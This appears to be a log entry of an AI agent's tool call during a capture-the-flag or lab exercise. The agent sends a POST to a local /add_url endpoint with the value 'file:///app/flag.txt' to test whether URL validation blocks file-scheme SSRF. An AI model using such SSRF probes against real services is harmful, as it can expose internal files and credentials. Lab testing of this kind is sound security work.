# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"验证 URL 校验功能是否支持 file:// 等内网/本地资源访问（SSRF 边界）","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"url":"file:///app/flag.txt"},"method":"POST","timeout":20,"url":"http://127.0.0.1:5003/add_url"},"identifier":"ssrf_file_scheme_probe"}
```

